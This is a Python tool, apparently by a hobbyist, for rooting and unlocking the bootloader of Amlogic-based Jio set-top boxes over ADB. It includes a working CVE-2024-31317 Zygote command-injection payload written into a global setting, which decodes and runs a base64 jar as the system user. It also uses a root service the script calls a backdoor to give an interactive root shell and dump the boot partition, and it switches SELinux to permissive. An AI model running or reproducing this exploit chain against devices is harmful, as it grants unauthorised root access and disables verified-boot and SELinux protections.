#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
MRvidh_STB Root & Bootloader Unlock Workstation
Created by : MRVIDH (www.youtube.com/@mrvidh)

Provides:
  1. Zero-Day Root Shell & Magisk boot.img Dumper (via sdknativeservice popen backdoor)
  2. Bootloader Unlock (via CVE-2024-31317 Zygote injection + Amlogic ISystemControl HIDL)
  3. SELinux Permissive toggling
"""

import os
import sys
import time
import subprocess
import base64
import shlex

BASE_DIR = os.path.dirname(os.path.abspath(__file__))
BIN_DIR  = os.path.join(BASE_DIR, "bin")
JARS_DIR = os.path.join(BASE_DIR, "jars")

ADB_BIN = os.path.join(BIN_DIR, "adb.exe") if os.name == "nt" else os.path.join(BIN_DIR, "adb")
if not os.path.exists(ADB_BIN):
    ADB_BIN = "adb"

FASTBOOT_BIN = os.path.join(BIN_DIR, "fastboot.exe") if os.name == "nt" else os.path.join(BIN_DIR, "fastboot")
if not os.path.exists(FASTBOOT_BIN):
    FASTBOOT_BIN = "fastboot"

GREEN  = "\033[92m"
YELLOW = "\033[93m"
CYAN   = "\033[96m"
RED    = "\033[91m"
BOLD   = "\033[1m"
NC     = "\033[0m"

if os.name == "nt":
    os.system("color")

def log(msg):
    ts = time.strftime("%H:%M:%S")
    print(f"[{ts}] {msg}", flush=True)

def adb(cmd, target=None, timeout=30):
    full_cmd = [ADB_BIN]
    if target:
        full_cmd.extend(["-s", target])
    if isinstance(cmd, list):
        full_cmd.extend(cmd)
    else:
        try:
            full_cmd.extend(shlex.split(cmd))
        except Exception:
            full_cmd.extend(cmd.split())
    try:
        res = subprocess.run(full_cmd, capture_output=True, text=True, timeout=timeout)
        combined = (res.stdout + " " + res.stderr).strip()
        if target and ("not found" in combined.lower() or "offline" in combined.lower() or "closed" in combined.lower()):
            try:
                subprocess.run([ADB_BIN, "connect", target], capture_output=True, text=True, timeout=5)
            except Exception:
                pass
            res = subprocess.run(full_cmd, capture_output=True, text=True, timeout=timeout)
        return (res.stdout if res.stdout else res.stderr).strip()
    except subprocess.TimeoutExpired:
        return "TIMEOUT"
    except Exception as e:
        return str(e)

def adb_shell(cmd_str, target=None, timeout=20):
    full_cmd = [ADB_BIN]
    if target:
        full_cmd.extend(["-s", target])
    full_cmd.extend(["shell", cmd_str])
    try:
        res = subprocess.run(full_cmd, capture_output=True, text=True, timeout=timeout)
        err = res.stderr.strip()
        if target and ("not found" in err.lower() or "offline" in err.lower() or "closed" in err.lower()):
            try:
                subprocess.run([ADB_BIN, "connect", target], capture_output=True, text=True, timeout=5)
            except Exception:
                pass
            res = subprocess.run(full_cmd, capture_output=True, text=True, timeout=timeout)
        return res.stdout.strip()
    except Exception:
        return ""

def get_connected_devices():
    devices = []
    try:
        res = subprocess.run([ADB_BIN, "devices"], capture_output=True, text=True, timeout=5)
        for line in res.stdout.splitlines()[1:]:
            parts = line.strip().split()
            if len(parts) >= 2 and parts[1] == "device":
                devices.append(parts[0])
    except Exception:
        pass
    return devices

def probe_port_open(host, port=5555, timeout=0.25):
    try:
        import socket
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(timeout)
        res = s.connect_ex((host, int(port)))
        s.close()
        return res == 0
    except Exception:
        return False

def resolve_target():
    if len(sys.argv) > 1 and sys.argv[1].strip():
        t = sys.argv[1].strip()
        if ":" not in t:
            t = f"{t}:5555"
        return t

    devs = get_connected_devices()
    if devs:
        return devs[0]

    for ip in ["192.168.1.193", "192.168.1.233", "192.168.50.2", "192.168.137.2"]:
        if probe_port_open(ip, 5555, timeout=0.25):
            log(f"[*] Found active port on {ip}:5555. Connecting...")
            try:
                subprocess.run([ADB_BIN, "connect", f"{ip}:5555"], capture_output=True, text=True, timeout=3)
            except Exception:
                pass
            devs = get_connected_devices()
            if devs:
                return devs[0]

    ans = input(f"{YELLOW}Enter STB IP Address [default: 192.168.1.193]: {NC}").strip() or "192.168.1.193"
    if ":" not in ans:
        ans = f"{ans}:5555"
    subprocess.run([ADB_BIN, "connect", ans], capture_output=True, text=True, timeout=8)
    return ans

# ==============================================================================
# FEATURE 1: ROOT SHELL & DUMP BOOT.IMG (sdknativeservice UID 0)
# ==============================================================================

def check_sdknativeservice(target):
    log("[*] Verifying com.jio.sdk.sdknativeservice backdoor...")
    svc_chk = adb_shell("service check com.jio.sdk.sdknativeservice", target)
    if "found" not in svc_chk.lower():
        log(f"{YELLOW}[!] sdknativeservice is not running. Re-enabling Jio SDK package...{NC}")
        adb_shell("pm enable com.jio.sdk", target)
        time.sleep(2)
        svc_chk = adb_shell("service check com.jio.sdk.sdknativeservice", target)
    
    if "found" in svc_chk.lower():
        log(f"    {GREEN}[✓] sdknativeservice is ACTIVE and running as UID 0 (root)!{NC}")
        return True
    else:
        log(f"{RED}[✗] Failed to reach sdknativeservice. Reboot the STB to start the service.{NC}")
        return False

def push_rootshell_jar(target):
    jar_path = os.path.join(JARS_DIR, "rootshell2.jar")
    if not os.path.exists(jar_path):
        log(f"{RED}[✗] rootshell2.jar missing from {JARS_DIR}!{NC}")
        return False
    remote_jar = "/data/local/tmp/rootshell2.jar"
    log(f"[*] Pushing rootshell2.jar to {remote_jar}...")
    adb(["push", jar_path, remote_jar], target=target)
    return True

def dump_boot_partition(target):
    print(f"\n{CYAN}{BOLD}======================================================================{NC}")
    print(f"{CYAN}{BOLD}  ⚡ EXTRACTING BOOT PARTITION VIA ZERO-DAY ROOT (sdknativeservice)   {NC}")
    print(f"{CYAN}{BOLD}======================================================================{NC}\n")

    if not check_sdknativeservice(target):
        return
    if not push_rootshell_jar(target):
        return

    # Detect slot
    slot = adb_shell("getprop ro.boot.slot_suffix", target).strip()
    if not slot or slot not in ("_a", "_b"):
        slot = "_a"
    part_name = f"boot{slot}"
    block_dev = f"/dev/block/by-name/{part_name}"
    log(f"[*] Active boot slot: {CYAN}{BOLD}{slot}{NC} ({block_dev})")

    # Verify root execution
    uid_test = adb_shell("CLASSPATH=/data/local/tmp/rootshell2.jar /system/bin/app_process / RootShell2 -c \"id\"", target)
    log(f"[*] Root Execution Probe Result: {GREEN}{uid_test}{NC}")

    if "uid=0" not in uid_test:
        log(f"{RED}[✗] Root probe did not return uid=0. Execution blocked by firmware.{NC}")
        return

    remote_out = "/data/local/tmp/boot.img"
    log(f"[*] Dumping partition: {block_dev} -> {remote_out} ...")
    dd_cmd = f"dd if={block_dev} of={remote_out} bs=4096"
    adb_shell(f'CLASSPATH=/data/local/tmp/rootshell2.jar /system/bin/app_process / RootShell2 -c "{dd_cmd}"', target, timeout=60)
    time.sleep(1)

    # Check size on device
    sz_chk = adb_shell(f"ls -l {remote_out}", target)
    log(f"    Target output: {sz_chk}")

    local_out = os.path.join(BASE_DIR, f"boot{slot}.img")
    local_main = os.path.join(BASE_DIR, "boot.img")
    log(f"[*] Pulling boot image to PC: {local_out} ...")
    adb(["pull", remote_out, local_out], target=target, timeout=120)

    # Also copy to boot.img
    try:
        import shutil
        if os.path.exists(local_out):
            shutil.copyfile(local_out, local_main)
    except Exception:
        pass

    adb_shell(f"rm -f {remote_out}", target)

    if os.path.exists(local_out) and os.path.getsize(local_out) > 1000000:
        sz_mb = round(os.path.getsize(local_out) / (1024 * 1024), 2)
        print(f"\n{GREEN}{BOLD}======================================================================{NC}")
        print(f"{GREEN}{BOLD}  🎉 SUCCESS: BOOT PARTITION DUMPED 100%!                             {NC}")
        print(f"{GREEN}{BOLD}======================================================================{NC}")
        print(f"  Extracted File: {CYAN}{local_out}{NC} ({sz_mb} MB)")
        print(f"  Standard Copy : {CYAN}{local_main}{NC}")
        print(f"\n👉 NEXT STEPS FOR MAGISK ROOT:")
        print(f"   1. Install Magisk APK on your Android phone or STB.")
        print(f"   2. Copy 'boot.img' to the device.")
        print(f"   3. In Magisk App -> Click 'Install' -> 'Select and Patch a File' -> Choose boot.img.")
        print(f"   4. Copy the resulting 'magisk_patched_*.img' back to this folder.")
        print(f"   5. Flash it via Fastboot: fastboot flash boot magisk_patched.img\n")
    else:
        log(f"{RED}[✗] Failed to dump boot image or file is empty.{NC}")

def interactive_root_shell(target):
    print(f"\n{CYAN}{BOLD}======================================================================{NC}")
    print(f"{CYAN}{BOLD}  💻 LAUNCHING INTERACTIVE ROOT SHELL (UID 0)                         {NC}")
    print(f"{CYAN}{BOLD}======================================================================{NC}")
    print(f"  Type any Linux shell command (e.g. 'id', 'ls /data', 'cat /proc/cpuinfo').")
    print(f"  Type 'exit' or press Ctrl+C to return to menu.\n")

    if not check_sdknativeservice(target):
        return
    if not push_rootshell_jar(target):
        return

    try:
        while True:
            cmd = input(f"{RED}{BOLD}root@{target}#{NC} ").strip()
            if not cmd:
                continue
            if cmd.lower() in ("exit", "quit", "q"):
                break
            res = adb_shell(f'CLASSPATH=/data/local/tmp/rootshell2.jar /system/bin/app_process / RootShell2 -c "{cmd}"', target, timeout=30)
            if res:
                print(res)
    except KeyboardInterrupt:
        print("\nExiting root shell.")

# ==============================================================================
# FEATURE 2: BOOTLOADER UNLOCK (CVE-2024-31317 + ISystemControl HIDL)
# ==============================================================================

def execute_bootenv_command(target, bootenv_args):
    jar_path = os.path.join(JARS_DIR, "bootenv.jar")
    if not os.path.exists(jar_path):
        log(f"{RED}[✗] bootenv.jar missing from {JARS_DIR}!{NC}")
        return False

    with open(jar_path, "rb") as f:
        jar_b64 = base64.b64encode(f.read()).decode("ascii")

    cmd = (
        f"echo {jar_b64} | base64 -d > /cache/be.jar && "
        f"CLASSPATH=/cache/be.jar:/vendor/framework/droidlogic.jar /system/bin/app_process / BootEnv {bootenv_args}"
    )

    payload = (
        f"LClass1;->method1(\n14\n--runtime-args\n--setuid=1000\n--setgid=1000\n--setgroups=1000\n"
        f"--runtime-flags=43267\n--target-sdk-version=29\n--nice-name=bootenv31317\n--invoke-with\n"
        f"{cmd} ;\n--app-data-dir=/data/user/0/com.android.tv.settings\n"
        f"--seinfo=platform:system_app:targetSdkVersion=29:complete\n"
        f"--package-name=com.android.tv.settings\nandroid.app.ActivityThread"
    )

    # Safety check
    cur = adb_shell("settings get global hidden_api_blacklist_exemptions", target)
    if cur and cur != "null":
        log("[*] Cleaning up dirty hidden_api_blacklist_exemptions...")
        adb_shell("settings delete global hidden_api_blacklist_exemptions", target)

    adb_shell("logcat -c", target)
    log("[*] Injecting CVE-2024-31317 payload into settings...")
    adb_shell(f'settings put global hidden_api_blacklist_exemptions "{payload}"', target)
    
    adb_shell("am force-stop com.android.tv.settings", target)
    time.sleep(1)
    log("[*] Triggering Zygote fork via Activity launch...")
    adb_shell("am start -n com.android.tv.settings/.MainSettings", target)
    time.sleep(2)

    log("[*] Cleaning up injection setting (CRITICAL - prevents bootloop)...")
    adb_shell("settings delete global hidden_api_blacklist_exemptions", target)
    time.sleep(3)

    logs = adb_shell("logcat -d | grep 'BootEnv'", target)
    if logs:
        log(f"    [BootEnv Log]: {logs}")
    return True

def unlock_bootloader(target):
    print(f"\n{YELLOW}{BOLD}======================================================================{NC}")
    print(f"{YELLOW}{BOLD}  ⚠️  STAGE 2: BOOTLOADER UNLOCK (CVE-2024-31317 + Amlogic HIDL)      {NC}")
    print(f"{YELLOW}{BOLD}======================================================================{NC}")
    print(f"{YELLOW}  WARNING & IMPORTANT REQUIREMENTS:")
    print("  1. Unlocking the bootloader switches Verified Boot to 'ORANGE' state.")
    print("  2. First boot after unlock FORCES A FACTORY RESET.")
    print("  3. You will need a physical USB Keyboard plugged into the STB to")
    print("     navigate the recovery screen if prompted.")
    print("  4. Widevine L1 (4K DRM) might downgrade to L3 on certain STBs.")
    print(f"======================================================================{NC}\n")

    patch = adb_shell("getprop ro.build.version.security_patch", target).strip()
    log(f"[*] Device Security Patch Level: {CYAN}{patch}{NC}")
    if patch and patch >= "2024-06-01":
        print(f"\n{RED}[!] WARNING: CVE-2024-31317 was patched in Google ASB June 2024 (2024-06-01).{NC}")
        print(f"    Your STB has patch level {patch}. The exploit might be blocked.")
        confirm = input("    Do you want to attempt unlocking anyway? (type 'YES'): ").strip()
        if confirm != "YES":
            print("Aborted.")
            return

    confirm2 = input("Are you SURE you want to unlock the bootloader? (type 'YES'): ").strip()
    if confirm2 != "YES":
        print("Aborted.")
        return

    log("[*] Executing U-Boot unlock bitmask modification: 'set lock 10100000'...")
    execute_bootenv_command(target, "set lock 10100000")

    print(f"\n{GREEN}[✓] Unlock command dispatched to Amlogic HAL!{NC}")
    print("[*] Rebooting STB to bootloader to verify unlock status...")
    adb(["reboot", "bootloader"], target=target)

    print("\n" + "=" * 70)
    print("  STB is now rebooting into Fastboot Mode!")
    print("  Run this command in terminal to verify:")
    print("      fastboot getvar unlocked")
    print("  To reboot back to Android:")
    print("      fastboot reboot")
    print("=" * 70 + "\n")

def read_bootloader_status(target):
    print(f"\n{CYAN}[*] Reading U-Boot Environment Lock & SELinux Status...{NC}")
    execute_bootenv_command(target, "read lock")
    execute_bootenv_command(target, "read lock_state")
    execute_bootenv_command(target, "read EnableSelinux")
    selinux = adb_shell("getenforce", target)
    print(f"[*] Android SELinux Enforce: {selinux}\n")

def set_selinux_permissive(target):
    print(f"\n{CYAN}[*] Setting U-Boot SELinux to Permissive...{NC}")
    execute_bootenv_command(target, "set EnableSelinux permissive")
    print(f"{GREEN}[✓] Set EnableSelinux=permissive. Reboot STB for it to take effect.{NC}\n")

def relock_bootloader(target):
    print(f"\n{RED}{BOLD}!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!{NC}")
    print(f"{RED}{BOLD}  ⚠️  CRITICAL WARNING: RE-LOCKING BOOTLOADER            {NC}")
    print(f"{RED}{BOLD}  Only re-lock if you are on 100% stock boot and system! {NC}")
    print(f"{RED}{BOLD}  If a custom/patched boot image is installed,           {NC}")
    print(f"{RED}{BOLD}  re-locking WILL PERMANENTLY BRICK THE STB!             {NC}")
    print(f"{RED}{BOLD}!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!{NC}\n")
    c = input("Type 'YES' to proceed with re-lock: ").strip()
    if c != "YES":
        print("Aborted.")
        return
    execute_bootenv_command(target, "set lock 10101000")
    execute_bootenv_command(target, "set EnableSelinux enforcing")
    print(f"{GREEN}[✓] Bootloader re-locked. Rebooting STB...{NC}")
    adb(["reboot"], target=target)

# ==============================================================================
# MAIN MENU
# ==============================================================================

def main():
    while True:
        print(f"\n{CYAN}{BOLD}======================================================================{NC}")
        print(f"{CYAN}{BOLD}       MRvidh_STB ROOT & BOOTLOADER UNLOCK WORKSTATION                {NC}")
        print(f"{CYAN}{BOLD}               Created by : MRVIDH (YouTube: @mrvidh)                 {NC}")
        print(f"{CYAN}{BOLD}======================================================================{NC}")
        print("  [1] ⚡ Dump boot.img (Extract Partition via Zero-Day Root for Magisk)")
        print("  [2] 💻 Interactive Root Shell (Live UID 0 Command Prompt '# ')")
        print("  [3] 🔓 Stage 2: Unlock Bootloader (Amlogic S905X4 / CVE-2024-31317)")
        print("  [4] 🛡️  Read Current Lock Bitmask & SELinux State")
        print("  [5] ⚙️  Set SELinux to Permissive (Run after bootloader unlock)")
        print("  [6] 🔒 Re-lock Bootloader (Safety restore to stock)")
        print("  [0] Exit")

        choice = input("\nEnter Option [0-6, default: 1]: ").strip() or "1"
        if choice == "0":
            break

        target = resolve_target()
        log(f"[*] Target STB: {CYAN}{BOLD}{target}{NC}")

        state = adb(["get-state"], target=target)
        if state != "device":
            log(f"{RED}[!] Device {target} is not connected in authorized 'device' state (Current: {state}).{NC}")
            log("    Please ensure STB is powered ON and USB debugging is enabled.")
            input("\nPress Enter to return to menu...")
            continue

        if choice == "1":
            dump_boot_partition(target)
        elif choice == "2":
            interactive_root_shell(target)
        elif choice == "3":
            unlock_bootloader(target)
        elif choice == "4":
            read_bootloader_status(target)
        elif choice == "5":
            set_selinux_permissive(target)
        elif choice == "6":
            relock_bootloader(target)

        input("\nPress Enter to continue...")

if __name__ == "__main__":
    main()
